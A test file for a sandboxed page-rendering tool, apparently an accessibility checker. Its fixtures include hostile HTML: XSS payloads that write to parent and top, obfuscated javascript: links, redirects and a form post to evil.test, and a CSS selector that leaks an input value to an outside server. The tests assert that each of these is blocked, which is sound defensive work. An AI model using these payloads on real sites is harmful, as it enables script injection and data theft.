/* E1, E4b, E5 (blocked styles, relative pictures), E7, E10 */
import test from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import { rig } from './stub.mjs';
import { BASE } from './util.mjs';
const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==', 'base64');
const filler = '<h1>Village news</h1><p>The bridge opens again on Monday after two weeks of work on the road.</p>';

test('E1 a hostile page cannot reach the parent, run code or use our API', async () => {
  const bad = `<html lang="en"><head><title>x</title><meta http-equiv="refresh" content="0;url=https://evil.test/r"><base href="https://evil.test/">
<script>parent.pwned=1;top.location='https://evil.test/s'</script><style>@font-face{font-family:z;src:url(${BASE}/api/page?u=font)}body{font-family:z;background:url(${BASE}/api/image?u=style)}</style>
<link rel="stylesheet" href="${BASE}/api/page?u=sheet"></head><body onload="parent.pwned=2">${filler}
<img src="${BASE}/api/image?u=img" alt="A bridge over the river" onerror="parent.pwned=3;parent.document.title='gone'">
<img src=x onerror=parent.pwned=4 alt="Second view of it"><svg><script>parent.pwned=5</script><a xlink:href="java&#10;script:parent.pwned=6"><text y="20">go</text></a></svg>
<form action="https://evil.test/f" method="post"><button>Send it</button></form><iframe srcdoc="<script>top.pwned=7</script>"></iframe><a href="javascript:parent.pwned=8">Read it</a><template><img src=x onerror=parent.pwned=9></template></body></html>`;
  /* Chrome hides these answers from tests, so a pass-through in front of the server writes down what was really asked and answered. */
  const seen = [], there = new URL(BASE);
  const pass = http.createServer((q, a) => {
    const up = http.request({ host: there.hostname, port: there.port, path: q.url, method: q.method, headers: { ...q.headers, 'accept-encoding': 'identity' } }, (res) => {
      const parts = [];
      res.on('data', (d) => parts.push(d)).on('end', () => {
        const body = Buffer.concat(parts);
        if (/\?u=(font|style|sheet|img)/.test(q.url)) seen.push({ url: q.url, status: res.statusCode, body: String(body), dest: q.headers['sec-fetch-dest'], site: q.headers['sec-fetch-site'] });
        a.writeHead(res.statusCode, res.headers); a.end(body);
      });
    });
    q.pipe(up);
  });
  await new Promise((ok) => pass.listen(0, '127.0.0.1', ok));
  const g = await rig({ pages: { 'https://news.test/': bad }, args: [`--host-resolver-rules=MAP ${there.host} 127.0.0.1:${pass.address().port}`] });
  try {
    const out = [];
    await g.page.unroute('**/api/page?*'); await g.page.unroute('**/api/image?*');
    await g.page.route('**/api/page?u=https*', (r) => r.fulfill({ contentType: 'text/html', headers: { 'x-final-url': 'https://news.test/' }, body: bad }));
    await g.context.route(/\.test\//, (r) => { out.push(r.request().resourceType() + ' ' + r.request().url()); return r.abort(); });
    const r = await g.run({ url: 'https://news.test/' });
    await g.page.waitForTimeout(500);
    const inside = await Promise.all(g.page.frames().filter((f) => /\/frame$/.test(f.url())).map((f) => f.evaluate(() => {
      const no = (fn) => { try { fn(); return 'open'; } catch { return 'blocked'; } };
      document.querySelectorAll('button')[0].click();
      const s = document.createElement('script'); s.textContent = 'window.inline=1'; document.body.append(s);
      return { doc: no(() => parent.document.title), store: no(() => localStorage.length), origin: self.origin, inline: window.inline || 0, scripts: document.querySelectorAll('script:not(:last-child),iframe').length, on: [...document.querySelectorAll('*')].filter((e) => e.getAttributeNames().some((n) => /^on/.test(n))).length };
    })));
    assert.equal(r.error, null);
    assert.equal(await g.page.evaluate(() => window.pwned), undefined);
    assert.equal(g.page.url(), BASE + '/engine-lab');
    assert.equal(inside.length, 2);
    for (const i of inside) assert.deepEqual(i, { doc: 'blocked', store: 'blocked', origin: 'null', inline: 0, scripts: 0, on: 0 });
    assert.ok(!out.some((u) => /^(document|script|xhr|fetch)/.test(u)), out.join());
    const kinds = new Set(seen.map((q) => q.url.split('u=')[1] + ' ' + q.dest));
    console.log('E1 page markup that asked our API:', seen.map((q) => `${q.url.split('u=')[1]} (${q.site}, ${q.dest}) ${q.status}`).join(', '));
    for (const q of seen) { assert.equal(q.site, 'cross-site'); assert.equal(q.status, 403); assert.match(q.body, /blocked_caller/); }
    assert.equal(kinds.size, 4);
  } finally { await g.close(); pass.closeAllConnections(); pass.close(); }
});

test('E4b pasted HTML makes no request to any outside host', async () => {
  const hits = [];
  const far = http.createServer((q, a) => { hits.push(q.url); a.writeHead(200, { 'content-type': /css/.test(q.url) ? 'text/css' : 'image/png', 'access-control-allow-origin': '*' }); a.end(/css/.test(q.url) ? 'p{margin:1px}' : PNG); });
  let sockets = 0;
  far.on('connection', () => { sockets++; });
  await new Promise((ok) => far.listen(0, '127.0.0.1', ok));
  const out = `http://127.0.0.1:${far.address().port}`;
  const html = `<html lang="en"><head><title>p</title><link rel="stylesheet" href="${out}/a.css"><link rel="preconnect" href="${out}"><link rel="dns-prefetch" href="${out}"><style>@import url(${out}/b.css);@font-face{font-family:q;src:url(${out}/f.woff2)}body{font-family:q}
input[value^="s"]{background:url(${out}/leak?s)}</style></head><body>${filler}<img src="${out}/p.jpg"><img srcset="${out}/q.jpg 2x" alt="A view of the bridge"><video poster="${out}/v.jpg"></video><input value="secret" aria-label="Code word"><svg><image href="${out}/i.png"/></svg></body></html>`;
  const g = await rig({ pages: { 'https://news.test/': html } });
  try {
    const r = await g.run({ html });
    await g.approve('all'); const p = await g.patch();
    await g.page.waitForTimeout(700);
    assert.equal(r.error, null);
    assert.equal(r.done.before, 1);
    assert.deepEqual([hits.length, sockets], [0, 0]);
    assert.deepEqual(g.on.images, []);
    assert.ok(!JSON.stringify(g.on.bodies).includes('secret'));
    assert.equal(p.check.after, r.done.after);
    await g.run({ url: 'https://news.test/' });
    console.log(`E4b pasted: 0 requests; the same page by address: ${new Set(hits).size} different ones (the counter works)`);
    assert.ok(hits.some((u) => /leak/.test(u)) && new Set(hits).size >= 6);
  } finally { await g.close(); far.closeAllConnections(); far.close(); }
});

test('E5 blocked styles end within 5 s with a note; relative pictures load from the page address', async () => {
  const html = `<html lang="en"><head><title>n</title><link rel="stylesheet" href="/slow.css"><link rel="stylesheet" href="/refused.css"></head><body>${filler}<img src="pics/a.png" alt="The new bridge"></body></html>`;
  const g = await rig({ pages: { 'https://news.test/today/index.html': html } });
  try {
    const pics = [];
    await g.context.route('https://news.test/**', (r) => { const u = r.request().url();
      if (/slow/.test(u)) return undefined;
      if (/pics/.test(u)) { pics.push(u); return r.fulfill({ contentType: 'image/png', body: PNG }); }
      return r.abort(); });
    const r = await g.run({ url: 'https://news.test/today/index.html' });
    assert.equal(r.error, null);
    assert.ok(r.wall < 5000, String(r.wall));
    assert.deepEqual(r.meta.notes, ['css-blocked']);
    assert.ok(pics.length && pics.every((u) => u === 'https://news.test/today/pics/a.png'));
    const w = await Promise.all(g.page.frames().filter((f) => /\/frame$/.test(f.url())).map((f) => f.evaluate(() => document.images[0].naturalWidth)));
    assert.deepEqual(w, [1, 1]);
  } finally { await g.close(); }
});

test('E7 a page built only by a script is never reported as 0 barriers', async () => {
  const app = '<!doctype html><html lang="en"><head><title>App</title><script src="/a.js"></script></head><body><div id="root"></div><noscript>You need to enable JavaScript to run this app, please turn it on now.</noscript></body></html>';
  const g = await rig({ pages: { 'https://app.test/': app } });
  try {
    for (const input of [{ url: 'https://app.test/' }, { html: app }]) {
      const r = await g.run(input);
      assert.equal(r.error?.code, 'js_only');
      assert.match(r.error.hint, /paste/);
      assert.ok(r.meta.notes.includes('js-only'));
      assert.equal(r.counts.length, 0); assert.ok(!r.order.includes('done'));
    }
  } finally { await g.close(); }
});

test('E10 clicks, middle clicks, forms and drags do not move the frame; a second load ends the run', async () => {
  const html = `<html lang="en"><head><title>n</title></head><body>${filler}<p><a id="l" href="https://go.test/x" target="_top">Read the story</a></p><form action="https://go.test/f"><input aria-label="Your town"><button>Send it</button></form></body></html>`;
  const g = await rig({ pages: { 'https://news.test/': html } });
  try {
    const went = [];
    await g.context.route('https://go.test/**', (r) => { went.push(r.request().url()); return r.abort(); });
    g.context.on('page', (p) => went.push('new page ' + p.url()));
    await g.run({ url: 'https://news.test/' });
    const f = g.page.frameLocator('#a iframe');
    await f.locator('#l').click({ force: true });
    await f.locator('#l').click({ button: 'middle', force: true });
    await f.locator('button').click({ force: true });
    await f.locator('input').press('Enter');
    await f.locator('#l').focus(); await f.locator('#l').press('Enter');
    await f.locator('#l').dragTo(f.locator('h1'), { force: true });
    await g.page.waitForTimeout(400);
    assert.deepEqual(went, []);
    assert.equal(g.page.frames().filter((x) => /\/frame$/.test(x.url())).length, 2);

    g.on.fix = () => 'hang';
    const bad = html.replace('<h1>', '<img src="data:image/gif;base64,R0lGODlhAQABAAAAACw="><h1>');
    await g.page.unroute('**/api/page?*');
    await g.page.route('**/api/page?*', (r) => r.fulfill({ contentType: 'text/html', body: bad }));
    const going = g.run({ url: 'https://news.test/' });
    while (g.on.asked.length < 1) await g.page.waitForTimeout(30);
    await g.page.evaluate(() => { document.querySelector('#a iframe').src = '/frame?again'; });
    const r = await going;
    assert.equal(r.error?.code, 'frame_navigated');
    assert.ok(!r.order.includes('done'));
    const late = await g.page.evaluate(async () => {
      const { createFrame } = await import('/engine/frame.js');
      const f = createFrame({ container: document.querySelector('#a') });
      await f.load('<html lang="en"><title>x</title><p>Some words on a page</p></html>', '');
      const again = new Promise((ok) => f.el.addEventListener('load', ok, { once: true }));
      f.el.src = '/frame?again'; await again;
      return f.call('ping').then(() => 'believed', (e) => e.code);
    });
    assert.equal(late, 'frame_navigated');
  } finally { await g.close(); }
});
